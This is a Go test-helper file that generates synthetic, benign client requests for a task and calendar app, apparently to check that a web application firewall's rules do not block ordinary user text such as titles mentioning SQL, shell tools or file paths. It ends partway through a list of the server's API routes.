package services

import (
	"context"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"math/rand/v2"
	"mime/multipart"
	"net"
	"net/http"
	"net/textproto"
	"net/url"
	"slices"
	"strings"
	"testing"
	"time"

	"ostiole/internal/model"
	"ostiole/internal/wafevent"
)

// td makes what Tendrils' web client sends, from a seed, with the shapes a
// server in use and the client's source showed. Names, text and ids are
// made up.
type td struct{ vw }

// id is a UUIDv7, as the server and the client write one.
func (g td) id() string {
	b := g.bytes(16)
	ms := uint64(1760000000000 + g.r.Int64N(1e10))
	for i := range 6 {
		b[i] = byte(ms >> (40 - 8*i))
	}
	b[6], b[8] = b[6]&0x0f|0x70, b[8]&0x3f|0x80
	return fmt.Sprintf("%x-%x-%x-%x-%x", b[0:4], b[4:6], b[6:8], b[8:10], b[10:16])
}

// token is a session's, a share's or an invitation's: 32 random bytes in
// base64url.
func (g td) token() string { return base64.RawURLEncoding.EncodeToString(g.bytes(32)) }

func (g td) b64url(n int) string { return base64.RawURLEncoding.EncodeToString(g.bytes(n)) }

// day is a local date, and instant a time as JavaScript writes one.
func (g td) day() string {
	return time.Date(2026, time.Month(1+g.r.IntN(12)), 1+g.r.IntN(28), 0, 0, 0, 0, time.UTC).Format(time.DateOnly)
}

func (g td) instant() string {
	return time.Date(2026, time.Month(1+g.r.IntN(12)), 1+g.r.IntN(28), g.r.IntN(24), g.r.IntN(60), g.r.IntN(60), g.r.IntN(1000)*1e6,
		time.UTC).Format("2006-01-02T15:04:05.000Z")
}

func (g td) clock() string { return fmt.Sprintf("%02d:%02d", g.r.IntN(24), 15*g.r.IntN(4)) }

// tdZones are time zones a browser names, with every shape IANA has: two
// and three parts, dashes, underscores and a sign.
var tdZones = []string{"UTC", "Europe/Berlin", "Asia/Kolkata", "Pacific/Auckland", "America/Argentina/Buenos_Aires",
	"America/Port-au-Prince", "America/North_Dakota/New_Salem", "Etc/GMT+5", "Etc/GMT-14"}

// tdTitles are what people call a task, a list, a space or a label, in
// the shapes that trip the rules: quotes curly and straight, a dash, an
// ampersand, brackets, punctuation, words that are commands, a database's
// name before a bracket and a backslash before a letter.
var tdTitles = []string{"Eat potato’s", "Call the plumber about the sink", "Renew passport — before May!", "Buy 2×4s & wood screws",
	"Read “The Lantern Keeper”", "Plan Sam's 40th (surprise!)", "Café run: oat milk, beans", "Garden & yard", "Work — Q4",
	"Who's bringing what?", "Sleep by 11", "Top 3 this week", "Watch the tide tables", "Kill the weeds (again)", "Echo Lake trip, day 2",
	"Pay rent / utilities", "50% off — ends Friday", "Ask: \"can we move it?\"", "Mi lista de la compra", "Büro aufräumen", "週末の買い物",
	"Set a time to find my keys", "Watch the retrieval logs", "Watch this, then nice work", "Share one event with a non-user (.ics download)",
	"Attach the file (PDF) to the claim", "Install the app on the old router for Sam /personal #", "Ask about the shared shelf toggle #",
	"Check the deploy against the old schema (item 43)", "Migrate the database (v2) first", `Move the readers into pkg\storage (item 8)`,
	`Back up C:\Users\sam\Documents`, "HTTP/3 on the proxy", "Large transfers block the HTTP/3 tunnel",
	"Fix cursor.execute() before get_user(id)", "Select a lead, then test create_user(name)"}

// tdProse is what goes in notes, comments and the journal: Markdown with
// lists, links, emphasis and code, and plain sentences.
var tdProse = []string{
	"- \"Are you still watching\" prompt\n- \"Watch together\" feature\n- Metadata retrieval for music (lyrics too) and films",
	"```\ndnf install bc gcc clang cmake gnuplot lvm2 ffmpeg\n```",
	"Use `dnf install ffmpeg` first",
	"It went swell",
	"I want to eat extra potato’s",
	"- [ ] milk\n- [x] eggs\n- [ ] bread (the seeded one)\n\nSee [the list](https://example.com/lists/groceries) for the rest.",
	"**Remember:** call before 5pm. It's the office on Maple St, not the depot.",
	"Walked the dog, then wrote for an hour. Felt good; tired by 9 though.",
	"Ideas:\n1. Ask Sam about the trip\n2. Look at flights, maybe Tuesday?\n3. Book the cabin -- if it's still free",
	"Use `git pull` before you start, then run the tests.",
	"> Done is better than perfect.\n\nStill, the shelf is crooked. Fix it this weekend & sand the edges.",
	"Notes from the call: budget's fine (≈ €1,200), deadline is the 14th, Jo will send the draft.",
	"Mañana: médico a las 10, después la farmacia.",
	"Results are at http://localhost:8000/runs/a5gvidze/files?path=pump_transient_3112, the old ones at [the lab box](http://127.0.0.1:8080/runs/7).",
	"Ask the user (Sam) before you confirm (or move) anything.",
	"Read-only roots for ffmpeg through x/sys/unix. The token is in ~/.config/agent/token; ~/.claude/settings.json stays as it is.",
	"The agent from ~/.jetbrains/acp.json (no AGENTS.md) reads CLAUDE.md too.",
	"Short texts skip the model (by design). The plan (capture.md:64) says one line goes through split-into-lines. Code: isShort (split.ts:29-33), used by organise() (session.ts:387); test capture.test.ts:97.",
	"It reported \"resync count 2\", and frame 3 was tasks.changed. It then passed `go test -race -count=2` alone.",
}

// tdPlaces are where an event happens, as people type it.
var tdPlaces = []string{"Café du Port, 12 Rue de la Paix", "Dr. Okafor's office (2nd floor)", "Home", "https://meet.example.com/abc-defg-hij",
	"Kitchen; bring the ladder", "Sam's — back garden", "東京駅 八重洲口", "Room 4.12 / Building B", "Watch Hill Park, by the swings"}

// tdQuestions are what people ask of a space.
var tdQuestions = []string{"What are the top three tasks to complete in the space?", "What's due before Friday?",
	"Which tasks wait on the plumber?", "Was habe ich diese Woche erledigt?", "Who's doing the groceries & the dishes?", "Sleep or work first?"}

// tdSearches are what people type into the search box.
var tdSearches = []string{"plumber", "Sam's", "café", "trip, day", "Q4 — work", "who", "schema (item 43)", "information_schema", `\d+ in the parser`, "http/3", "block the HTTP/3"}

// tdToolTitles are titles of tasks and pages about a tool, which begin
// with its name, as one called "GZIP compression" did on a server in use.
var tdToolTitles = []string{"GZIP compression", "Rustup on the laptop", "Wget the nightly build", "Tmux config cleanup",
	"Sudo rules for the build box", "Rsync the photos to the NAS", "Mysql dump before the move", "Grep the old logs for 502s"}

// tdPlaceNames and tdAddresses are a saved place's name and address, as
// people type or paste them.
var tdPlaceNames = []string{"Home", "Work", "Gym (downtown)", "Sam's place", "Café du Port", "Mum & Dad's"}

var tdAddresses = []string{"7 Rue de l'Exemple, 00000 Ville", "4100 Sample Ave NW, Suite #210, Exampletown, ST 00000", "Musterstraße 5, 00000 Musterstadt",
	"例県例市例町1-2-3", "c/o Sam O'Neill, 7 Example Rd (back door)", "Unit 3/14 Example St; ring twice", "Flat 2, 1 Example Way - side gate"}

func (g td) title() string { return g.pick(tdTitles...) }
func (g td) prose() string { return g.pick(tdProse...) }

// tdEndpoints are push service addresses in the shapes browsers' services
// write them: a long base64url path, a colon in the path, a query with an
// encoded token.
func (g td) endpoint() string {
	switch g.r.IntN(4) {
	case 0:
		return "https://updates.push.example.org/wpush/v2/gAAAAAB" + g.b64url(120)
	case 1:
		return "https://fcm.example.net/fcm/send/" + g.b64url(16) + ":APA91b" + g.b64url(100)
	case 2:
		return "https://web.push.example.com/" + g.b64url(90)
	default:
		return "https://wns2-par02p.notify.example.net/w/?token=" + url.QueryEscape(base64.StdEncoding.EncodeToString(g.bytes(150)))
	}
}

// credential is a passkey's answer as the browser's toJSON writes it, for
// signing in or, with an attestation, for registering.
func (g td) credential(register bool) map[string]any {
	id := g.b64url(16 + g.r.IntN(48))
	response := map[string]any{"clientDataJSON": g.b64url(120 + g.r.IntN(100)), "authenticatorData": g.b64url(37)}
	if register {
		response["attestationObject"] = g.b64url(200 + g.r.IntN(400))
		response["transports"] = []string{g.pick("internal", "hybrid", "usb"), "hybrid"}
		response["publicKeyAlgorithm"] = -7
		response["publicKey"] = g.b64url(91)
	} else {
		response["signature"] = g.b64url(70 + g.r.IntN(3))
		response["userHandle"] = g.b64url(32)
	}
	return map[string]any{"id": id, "rawId": id, "type": "public-key", "authenticatorAttachment": g.pick("platform", "cross-platform"),
		"clientExtensionResults": map[string]any{"credProps": map[string]any{"rk": true}}, "response": response}
}

func (g td) rule() string {
	return g.pick("FREQ=DAILY", "FREQ=DAILY;INTERVAL=3", "FREQ=WEEKLY;BYDAY=MO", "FREQ=WEEKLY;INTERVAL=2;BYDAY=MO,WE,FR;COUNT=5",
		"FREQ=MONTHLY;BYMONTHDAY=-1", "FREQ=MONTHLY;INTERVAL=3;BYDAY=2TU;UNTIL=20271231", "FREQ=MONTHLY;BYDAY=-1FR", "FREQ=YEARLY;BYMONTH=2;BYMONTHDAY=29",
		"FREQ=WEEKLY;BYDAY=SU", "FREQ=MONTHLY;BYDAY=MO,TU,WE,TH,FR;BYSETPOS=-1")
}

func (g td) when() map[string]any {
	if g.r.IntN(2) == 0 {
		return map[string]any{"date": g.day(), "time": nil}
	}
	return map[string]any{"date": g.day(), "time": g.clock()}
}

func (g td) goal() map[string]any {
	switch g.r.IntN(3) {
	case 0:
		return map[string]any{"mode": "metric", "metric": map[string]any{"start": 0, "target": 12.5, "unit": g.pick("km", "books", "pages read", "€")}}
	case 1:
		return map[string]any{"mode": "habit", "habit": map[string]any{"period": g.pick("day", "week", "month"), "target": 1 + g.r.IntN(5),
			"days": []string{"MO", "WE", "FR"}, "week_start": 1, "direction": g.pick("build", "break"), "limit": nil}}
	default:
		return map[string]any{"mode": g.pick("tasks", "manual"), "manual": nil}
	}
}

// tdRequest is one request of the client's. upload names a file sent as
// a form's part, parts are a form's parts in order, and access is a
// share's access token. header holds an agent's headers, which sends it
// with its token in place of the session.
type tdRequest struct {
	method, path, body, upload, access string
	parts                              []tdPart
	header                             map[string]string
}

// tdPart is a form's part: a field, or a file when it has a file name.
type tdPart struct{ name, file, kind, data string }

func tdGet(path string) tdRequest         { return tdRequest{method: "GET", path: path} }
func tdBody(m, p string, b any) tdRequest { return tdRequest{method: m, path: p, body: vwJSON(b)} }
func tdQuery(pairs ...string) string      { return "?" + tdValues(pairs...).Encode() }
func tdValues(pairs ...string) url.Values {
	v := url.Values{}
	for i := 0; i+1 < len(pairs); i += 2 {
		v.Set(pairs[i], pairs[i+1])
	}
	return v
}

// requests is one session's worth: the views a day starts with, a task
// made, moved, edited and finished, the journal, comments, sharing,
// notifications and the account's settings.
func (g td) requests() []tdRequest {
	const api = "/api/v1"
	space, task, other, user, tz := g.id(), g.id(), g.id(), g.id(), g.pick(tdZones...)
	day := g.day()
	rs := []tdRequest{
		tdGet("/signin?next=" + url.QueryEscape(g.pick("/today", "/horizon", "/spaces/"+space, "/tasks/"+task))),
		tdGet(api + "/config"),
		tdGet(api + "/auth/me"),
		tdGet(api + "/views/counts" + tdQuery("tz", tz)),
		tdGet(api + "/views/today" + tdQuery("space", space, "tz", tz, "assignee", user)),
		tdGet(api + "/views/horizon" + tdQuery("from", day, "days", "1", "space", space, "types", "due,start,goal,repeat", "tz", tz)),
		tdGet(api + "/views/done" + tdQuery("before", g.instant(), "limit", "50", "space", space, "tz", tz)),
		tdGet(api + "/views/goals" + tdQuery("space", space, "status", g.pick("open", "done", "all"), "tz", tz)),
		tdGet(api + "/focus" + tdQuery("tz", tz)),
		tdGet(api + "/tasks" + tdQuery("space", space, "parent", g.pick("root", task), "completed", "recent", "lists", g.pick("include", "exclude"))),
		tdGet(api + "/tasks/" + task),
		tdGet(api + "/tasks/" + task + "/checkins" + tdQuery("before", g.instant(), "limit", "20")),
		tdGet(api + "/tasks/" + task + "/comments" + tdQuery("before", g.id(), "limit", "30")),
		tdGet(api + "/tasks/" + task + "/habit-stats?days=365"),
		tdGet(api + "/journal/days" + tdQuery("from", g.day(), "to", g.day())),
		tdGet(api + "/journal/days/" + day),
		tdGet(api + "/day-plan/" + day),
		tdGet(api + "/search" + tdQuery("q", g.pick(tdSearches...), "limit", "8", "kinds", "task,goal")),
		tdGet(api + "/spaces/" + space + "/recall?" + url.Values{"title": {g.title()}, "label": {g.pick("ai", "friend", "Q4 — work"), "fea"}}.Encode()),
		tdGet(api + "/tasks/" + task + "/recall" + tdQuery("title", g.title())),
		tdGet(api + "/spaces?archived=true"),
		tdGet(api + "/spaces/" + space + "/labels"),
		tdGet(api + "/notifications" + tdQuery("unread", "true", "limit", "20")),
		tdGet(api + "/shares" + tdQuery("space", space, "target", task)),
		tdGet(api + "/admin/users" + tdQuery("q", g.pick("sam", "jo@example.com"), "cursor", g.b64url(24), "limit", "50")),
		tdGet(api + "/admin/audit" + tdQuery("event", "auth.login", "user", user, "since", g.instant(), "until", g.instant(), "limit", "100")),
		tdBody("POST", api+"/tasks", map[string]any{"id": task, "space_id": space, "parent_id": g.pick(other, ""), "kind": g.pick("task", "goal", "list"),
			"title": g.title(), "notes": g.prose(), "priority": g.r.IntN(4), "start": g.when(), "due": g.when(), "tz": tz,
			"recurrence": map[string]any{"rule": g.rule(), "mode": g.pick("schedule", "after_completion")}, "labels": []string{g.id(), g.id()},
			"goal": g.goal(), "position": map[string]any{"after_id": other}, "assignees": []string{user}}),
		tdBody("PATCH", api+"/tasks/"+task, map[string]any{"title": g.title(), "notes": g.prose(), "priority": 2, "due": g.when(),
			"recurrence": nil, "attention_days": 14, "version": 1 + g.r.IntN(40)}),
		tdBody("POST", api+"/tasks/"+task+"/move", map[string]any{"parent_id": other, "space_id": space, "position": map[string]any{"before_id": g.id()}}),
		tdBody("POST", api+"/tasks/"+task+"/complete", map[string]any{"at": g.instant(), "occurrence": g.day(), "completion_id": g.id()}),
		tdBody("POST", api+"/tasks/"+task+"/undo", map[string]any{"completion_id": g.id()}),
		{method: "POST", path: api + "/tasks/" + task + "/reopen"},
		{method: "DELETE", path: api + "/tasks/" + task},
		{method: "POST", path: api + "/tasks/" + task + "/restore"},
		tdBody("POST", api+"/tasks/"+task+"/checkins", map[string]any{"id": g.id(), "value": 3.5, "delta": -1, "note": g.prose(), "at": g.instant()}),
		{method: "DELETE", path: api + "/checkins/" + g.id()},
		tdBody("PUT", api+"/journal/days/"+day, map[string]any{"body": g.prose(), "checkin_note": g.prose(), "ideas": g.prose(),
			"checked_in": true, "if_updated_at": g.instant()}),
		tdBody("POST", api+"/journal/notes", map[string]any{"id": g.id(), "date": day, "task_id": task, "body": g.prose()}),
		tdBody("PATCH", api+"/journal/notes/"+g.id(), map[string]any{"body": g.prose(), "if_updated_at": g.instant()}),
		tdBody("PUT", api+"/focus"+tdQuery("tz", tz), map[string]any{"task_ids": []string{task, other, g.id()}}),
		{method: "POST", path: api + "/focus/dismiss" + tdQuery("tz", tz)},
		{method: "POST", path: api + "/attention/" + task + "/dismiss" + tdQuery("tz", tz)},
		tdBody("PUT", api+"/day-plan/"+day, map[string]any{"task_ids": []string{task, other}}),
		tdBody("POST", api+"/recurrence/preview", map[string]any{"rule": g.rule(), "mode": "schedule", "anchor": g.when(), "tz": tz, "count": 5}),
		tdBody("POST", api+"/tasks/"+task+"/comments", map[string]any{"body": g.prose()}),
		tdBody("PATCH", api+"/comments/"+g.id(), map[string]any{"body": g.prose()}),
		tdBody("PUT", api+"/tasks/"+task+"/assignees", map[string]any{"user_ids": []string{user, g.id()}}),
		tdBody("POST", api+"/tasks/"+task+"/reminders", map[string]any{"kind": "absolute", "at": g.instant()}),
		tdBody("POST", api+"/tasks/"+task+"/reminders", map[string]any{"kind": "relative", "offset_minutes": -30, "anchor": g.pick("due", "start"), "at_time": g.clock()}),
		tdBody("POST", api+"/tasks/"+task+"/snooze", map[string]any{"until": g.instant()}),
		{method: "DELETE", path: api + "/reminders/" + g.id()},
		tdBody("POST", api+"/spaces", map[string]any{"name": g.title(), "color": g.pick("moss", "ocean", "h212")}),
		tdBody("PATCH", api+"/spaces/"+space, map[string]any{"name": g.title(), "archived": false}),
		tdBody("DELETE", api+"/spaces/"+space, map[string]any{"confirm": g.title()}),
		tdBody("POST", api+"/spaces/"+space+"/labels", map[string]any{"name": g.title(), "color": "plum"}),
		tdBody("PATCH", api+"/spaces/"+space+"/members/"+user, map[string]any{"role": g.pick("member", "viewer")}),
		tdBody("POST", api+"/spaces/"+space+"/invitations", map[string]any{"email": g.email(), "role": "member"}),
		tdBody("POST", api+"/notifications/read", map[string]any{"ids": []string{g.id(), g.id()}}),
		tdBody("PATCH", api+"/notify/prefs", map[string]any{"push_reminders": true, "digest_time": g.clock(), "quiet_enabled": true,
			"quiet_start": "22:00", "quiet_end": "07:30", "default_reminder_time": g.clock(), "badge_source": "today", "checkin_time": g.clock()}),
		tdBody("POST", api+"/push/subscriptions", map[string]any{"endpoint": g.endpoint(), "keys": map[string]any{"p256dh": g.b64url(65), "auth": g.b64url(16)}}),
		tdBody("PATCH", api+"/auth/me", map[string]any{"display_name": g.pick("Sam O'Neill", "Jo-Anne", "Ana María"), "timezone": tz, "week_start": 1}),
		tdBody("POST", api+"/auth/passkey/login/finish", map[string]any{"credential": g.credential(false), "remember_device": true}),
		tdBody("POST", api+"/auth/passkeys/register/finish", map[string]any{"credential": g.credential(true), "nickname": g.pick("Sam's laptop", "Phone (work)")}),
		tdBody("POST", api+"/auth/stepup/verify", map[string]any{"method": "totp", "code": fmt.Sprintf("%06d", g.r.IntN(1e6))}),
		tdBody("POST", api+"/auth/stepup/verify", map[string]any{"method": "recovery", "code": "7k2mq-x9c4d"}),
		tdBody("POST", api+"/auth/mfa/verify", map[string]any{"method": "email", "code": fmt.Sprintf("%06d", g.r.IntN(1e6)), "remember_device": false}),
		tdBody("POST", api+"/shares", map[string]any{"space_id": space, "kind": "tree", "target_id": task, "expires_at": g.instant(), "max_uses": 10,
			"include_notes": true, "show_people": false, "note": g.prose()}),
		{method: "GET", path: api + "/public/shares/" + g.token() + "/tree", access: g.token()},
		tdGet(api + "/public/shares/" + g.token() + "/attachments/" + g.id() + "/thumb" + tdQuery("access", g.token())),
		tdBody("POST", api+"/import/tasks?dry_run=1", map[string]any{"space_id": space, "parent_id": nil, "source": "todoist", "items": []any{
			map[string]any{"kind": "list", "title": g.title(), "children": []any{
				map[string]any{"kind": "task", "title": g.title(), "notes": g.prose(), "priority": 1, "due": g.when(),
					"recurrence": map[string]any{"rule": g.rule(), "mode": "schedule"}, "comments": []string{g.prose(), g.prose()}}}},
			map[string]any{"kind": "task", "title": g.title()}}}),
		tdBody("PATCH", api+"/admin/settings", map[string]any{"instance_name": g.pick("Our Plans", "Sam & Jo's tasks"), "registration_open": false,
			"members_can_create_spaces": true, "require_mfa": true, "mfa_remember_days": 30, "attachment_max_mb": 25, "space_quota_mb": 500}),
		tdBody("POST", api+"/admin/invites", map[string]any{"email": g.email(), "expires_in_hours": 72, "max_uses": 1, "send_email": true}),
		tdBody("POST", api+"/admin/smtp/test", map[string]any{"to": g.email()}),
		tdBody("PATCH", api+"/admin/users/"+user, map[string]any{"is_admin": false, "disabled": true}),
		tdBody("DELETE", api+"/admin/users/"+user, map[string]any{"transfers": map[string]any{space: g.id()}, "delete_spaces": []string{g.id()},
			"confirm_email": g.email()}),
		tdBody("DELETE", api+"/auth/me", map[string]any{"delete_spaces": []string{space}, "confirm_email": g.email()}),
		{method: "POST", path: api + "/tasks/" + task + "/attachments", upload: g.pick("receipt.pdf", "IMG_2041.jpeg", "floor-plan_v2.png", "Quarterly plan (final).pdf", "Café menu – v2.jpg")},
	}
	// A habit's nudges, with a message that, as often as not, begins with a
	// command's name.
	message := func() string {
		return g.pick("Sleep is worth more than one more episode", "Time to stretch", "Watch your posture!", "Kill the screen, read a chapter",
			"Drink water (a full glass)", "Who's walking the dog?", "", g.title())
	}
	place := g.id()
	return append(rs,
		// Saved places, a task's arrive and leave tags, an event's place, and
		// the keys iPhone Shortcuts tells of an arrival with.
		tdGet(api+"/places"),
		tdGet(api+"/places/links"),
		tdGet(api+"/places/"+place+"/tasks"),
		tdBody("POST", api+"/places", map[string]any{"name": g.pick(tdPlaceNames...), "address": g.pick(tdAddresses...), "travel_minutes": 20}),
		tdBody("PATCH", api+"/places/"+place, map[string]any{"name": g.pick(tdPlaceNames...), "address": g.pick(tdAddresses...), "travel_minutes": nil}),
		tdBody("PATCH", api+"/places/"+place, map[string]any{"address": nil}),
		tdRequest{method: "DELETE", path: api + "/places/" + place},
		tdGet(api+"/places/keys"),
		tdBody("POST", api+"/places/keys", map[string]any{"name": g.pick("Phone", "Sam's iPhone", "Work phone (old)")}),
		tdRequest{method: "DELETE", path: api + "/places/keys/" + g.id()},
		tdBody("PUT", api+"/tasks/"+task+"/places", map[string]any{"links": []any{map[string]any{"place_id": place, "event": "arrive"},
			map[string]any{"place_id": g.id(), "event": "leave"}}}),
		tdBody("PUT", api+"/tasks/"+task+"/places", map[string]any{"links": []any{}}),
		tdBody("PUT", api+"/tasks/"+task+"/place", map[string]any{"place_id": place}),
		tdRequest{method: "DELETE", path: api + "/tasks/" + task + "/place"},
		g.placeEvent(place, g.pick("arrive", "leave")),
		tdBody("PUT", api+"/tasks/"+task+"/nudge", map[string]any{"enabled": true, "kind": "times", "times": []string{g.clock(), g.clock()},
			"vary": true, "message": message()}),
		tdBody("PUT", api+"/tasks/"+task+"/nudge", map[string]any{"enabled": true, "kind": "interval", "every_minutes": 90,
			"window_start": "08:00", "window_end": "21:30", "vary": false, "message": message()}),
		tdBody("POST", api+"/tasks/"+task+"/nudge/pause", map[string]any{"paused": true}),
		// Events, a series' occurrences and the calendar.
		tdBody("POST", api+"/tasks", map[string]any{"id": g.id(), "space_id": space, "kind": "event", "title": g.title(),
			"start": map[string]any{"date": day, "time": "09:30"}, "end": map[string]any{"date": day, "time": "11:00"}, "tz": tz,
			"location": g.pick(tdPlaces...), "busy": true, "tentative": false, "travel_minutes": 15}),
		tdBody("PATCH", api+"/tasks/"+task, map[string]any{"location": g.pick(tdPlaces...), "tentative": true, "version": 4}),
		tdBody("POST", api+"/tasks/"+task+"/occurrences/"+day+"/detach", map[string]any{"id": g.id(), "start": g.when(), "end": g.when(),
			"title": g.title(), "notes": g.prose(), "location": g.pick(tdPlaces...)}),
		tdRequest{method: "POST", path: api + "/tasks/" + task + "/occurrences/" + day + "/skip"},
		tdRequest{method: "DELETE", path: api + "/tasks/" + task + "/occurrences/" + day + "/skip"},
		tdBody("POST", api+"/import/tasks", map[string]any{"space_id": space, "source": "ics", "items": []any{
			map[string]any{"kind": "event", "title": g.title(), "notes": g.prose(), "location": g.pick(tdPlaces...), "start": g.when(), "end": g.when(),
				"busy": false, "tentative": true, "travel_minutes": 30, "except_dates": []string{day}}}}),
		tdBody("PUT", api+"/spaces/"+space+"/busy-share", map[string]any{"enabled": true}),
		tdGet(api+"/calendar/feed"+tdQuery("from", day, "days", "14")),
		tdRequest{method: "POST", path: api + "/reviews/current/dismiss" + tdQuery("kind", g.pick("weekly", "daily"), "period", day)},
		tdRequest{method: "POST", path: api + "/focus/reviewed"},
		g.tool(false, "create_task", map[string]any{"title": g.title(), "kind": "event", "start": day + "T18:00", "end": day + "T19:30",
			"location": g.pick(tdPlaces...)}),
		g.tool(false, "update_task", map[string]any{"task_id": task, "version": 2, "location": g.pick(tdPlaces...)}))
}

// placeEvent is iPhone Shortcuts telling of an arrival at a place or a
// leaving, with a key in place of the session, as Tendrils' guide sets it
// up.
func (g td) placeEvent(place, event string) tdRequest {
	r := tdBody("POST", "/api/v1/places/events", map[string]any{"place": place, "event": event})
	r.header = map[string]string{"Authorization": "Bearer tpk_" + g.token(), "Accept": "*/*", "Accept-Language": "en-GB,en;q=0.9",
		"User-Agent": g.pick("Shortcuts/2611.0.4 CFNetwork/3826.500.111 Darwin/25.0.0", "BackgroundShortcutRunner/2611.0.4 CFNetwork/3826.500.111 Darwin/25.0.0")}
	return r
}

// referred is r with the Referer a browser sends from Tendrils' own page,
// and without the session.
func referred(r tdRequest) tdRequest {
	r.header = map[string]string{"Referer": "http://plan.example.com/jabber"}
	return r
}

// tdRoutes are the server's routes, every one, whose paths CRS reads for
// commands since 4.30.
const tdRoutes = `
DELETE /api/v1/admin/ai/providers/{id}
DELETE /api/v1/admin/ai/speech
DELETE /api/v1/admin/invites/{id}
DELETE /api/v1/admin/users/{id}
DELETE /api/v1/agents/grants/{id}
DELETE /api/v1/ai/jobs/{id}
DELETE /api/v1/ai/keys/{kind}
DELETE /api/v1/ai/spaces/{id}/summary
DELETE /api/v1/attachments/{id}
DELETE /api/v1/auth/me
DELETE /api/v1/auth/passkeys/{id}
DELETE /api/v1/auth/sessions/{id}
DELETE /api/v1/auth/totp
DELETE /api/v1/auth/trusted-devices/{id}
DELETE /api/v1/calendar/busy-feed
DELETE /api/v1/checkins/{id}
DELETE /api/v1/comments/{id}
DELETE /api/v1/journal/notes/{id}
DELETE /api/v1/labels/{id}
DELETE /api/v1/pages/{id}
DELETE /api/v1/places/keys/{id}
DELETE /api/v1/places/{id}
DELETE /api/v1/push/subscriptions/{id}
DELETE /api/v1/reminders/{id}
DELETE /api/v1/reviews
DELETE /api/v1/reviews/{id}
DELETE /api/v1/shares/{id}
DELETE /api/v1/spaces/{id}
DELETE /api/v1/spaces/{id}/invitations/{invId}
DELETE /api/v1/spaces/{id}/join-links/{linkId}
DELETE /api/v1/spaces/{id}/members/{userId}
DELETE /api/v1/spaces/{id}/transfer
DELETE /api/v1/tasks/{id}
DELETE /api/v1/tasks/{id}/agent
DELETE /api/v1/tasks/{id}/nudge
DELETE /api/v1/tasks/{id}/occurrences/{date}/skip
DELETE /api/v1/tasks/{id}/place
DELETE /api/v1/tasks/{id}/reminders/defaults/{slot}/off
DELETE /api/v1/tasks/{id}/reminders/mute
DELETE /api/v1/tokens/{id}
DELETE /api/v1/trash/{id}
GET /api/v1/admin/agent-access
GET /api/v1/admin/ai
GET /api/v1/admin/ai/providers/{id}/models
GET /api/v1/admin/ai/speech/models
GET /api/v1/admin/ai/users
GET /api/v1/admin/audit
GET /api/v1/admin/audit/events
GET /api/v1/admin/backups
GET /api/v1/admin/invites
GET /api/v1/admin/settings
GET /api/v1/admin/status
GET /api/v1/admin/storage
GET /api/v1/admin/users
GET /api/v1/admin/users/{id}/deletion
GET /api/v1/agents
GET /api/v1/agents/runs/{id}
GET /api/v1/ai/findings
GET /api/v1/ai/jobs/{id}
GET /api/v1/ai/rescue/card
GET /api/v1/ai/spaces/{id}/summary
GET /api/v1/ai/status
GET /api/v1/ai/usage
GET /api/v1/attachments/{id}
GET /api/v1/attachments/{id}/info
GET /api/v1/attachments/{id}/preview
GET /api/v1/attachments/{id}/thumb
GET /api/v1/auth/me
GET /api/v1/auth/me/deletion
GET /api/v1/auth/me/export
GET /api/v1/auth/mfa
GET /api/v1/auth/sessions
GET /api/v1/calendar/busy-feed
GET /api/v1/calendar/feed
GET /api/v1/clashes
GET /api/v1/config
GET /api/v1/day-plan/{date}
GET /api/v1/events
GET /api/v1/focus
GET /api/v1/health
GET /api/v1/invitations
GET /api/v1/invites/{token}
GET /api/v1/journal/days
GET /api/v1/journal/days/{date}
GET /api/v1/notifications
GET /api/v1/notifications/count
GET /api/v1/notify/prefs
GET /api/v1/nudges
GET /api/v1/pages/prompts
GET /api/v1/pages/search
GET /api/v1/pages/{id}
GET /api/v1/places
GET /api/v1/places/keys
GET /api/v1/places/links
GET /api/v1/places/{id}/tasks
GET /api/v1/proposals
GET /api/v1/proposals/{id}
GET /api/v1/public/calendar/{file}
GET /api/v1/public/join/{token}
GET /api/v1/public/shares/{token}/attachments/{id}
GET /api/v1/public/shares/{token}/attachments/{id}/thumb
GET /api/v1/public/shares/{token}/event.ics
GET /api/v1/public/shares/{token}/goal
GET /api/v1/public/shares/{token}/horizon
GET /api/v1/public/shares/{token}/tree
GET /api/v1/push/subscriptions
GET /api/v1/push/vapid
GET /api/v1/ready
GET /api/v1/reviews/checkins
GET /api/v1/reviews/current
GET /api/v1/search
GET /api/v1/shares
GET /api/v1/shares/{id}/access
GET /api/v1/spaces
GET /api/v1/spaces/{id}
GET /api/v1/spaces/{id}/activity
GET /api/v1/spaces/{id}/agents
GET /api/v1/spaces/{id}/ai-policy
GET /api/v1/spaces/{id}/busy-share
GET /api/v1/spaces/{id}/export.md
GET /api/v1/spaces/{id}/invitations
GET /api/v1/spaces/{id}/join-links
GET /api/v1/spaces/{id}/labels
GET /api/v1/spaces/{id}/link-targets
GET /api/v1/spaces/{id}/lists
GET /api/v1/spaces/{id}/members
GET /api/v1/spaces/{id}/pages
GET /api/v1/spaces/{id}/recall
GET /api/v1/tasks
GET /api/v1/tasks/{id}
GET /api/v1/tasks/{id}/activity
GET /api/v1/tasks/{id}/agent/grants
GET /api/v1/tasks/{id}/agent/runs
GET /api/v1/tasks/{id}/attachments
GET /api/v1/tasks/{id}/checkins
GET /api/v1/tasks/{id}/clashes
GET /api/v1/tasks/{id}/comments
GET /api/v1/tasks/{id}/event.ics
GET /api/v1/tasks/{id}/habit-stats
GET /api/v1/tasks/{id}/journal
GET /api/v1/tasks/{id}/recall
GET /api/v1/tasks/{id}/reminders
GET /api/v1/tokens
GET /api/v1/transfer-offers
GET /api/v1/trash
GET /api/v1/usage
GET /api/v1/views/counts
GET /api/v1/views/done
GET /api/v1/views/goals
GET /api/v1/views/horizon
GET /api/v1/views/today
PATCH /api/v1/admin/agent-access
PATCH /api/v1/admin/ai
PATCH /api/v1/admin/ai/providers/{id}
PATCH /api/v1/admin/ai/users/{id}
PATCH /api/v1/admin/settings
PATCH /api/v1/admin/users/{id}
PATCH /api/v1/agents/{id}
PATCH /api/v1/auth/me
PATCH /api/v1/auth/mfa
PATCH /api/v1/auth/passkeys/{id}
PATCH /api/v1/comments/{id}
PATCH /api/v1/day-plan/{date}
PATCH /api/v1/focus
PATCH /api/v1/journal/notes/{id}
PATCH /api/v1/labels/{id}
PATCH /api/v1/notify/prefs
PATCH /api/v1/pages/{id}
PATCH /api/v1/places/{id}
PATCH /api/v1/shares/{id}
PATCH /api/v1/spaces/{id}
PATCH /api/v1/spaces/{id}/members/{userId}
PATCH /api/v1/tasks/{id}
POST /api/v1/admin/ai/providers
POST /api/v1/admin/ai/providers/{id}/check
POST /api/v1/admin/ai/providers/{id}/test
POST /api/v1/admin/ai/speech/test
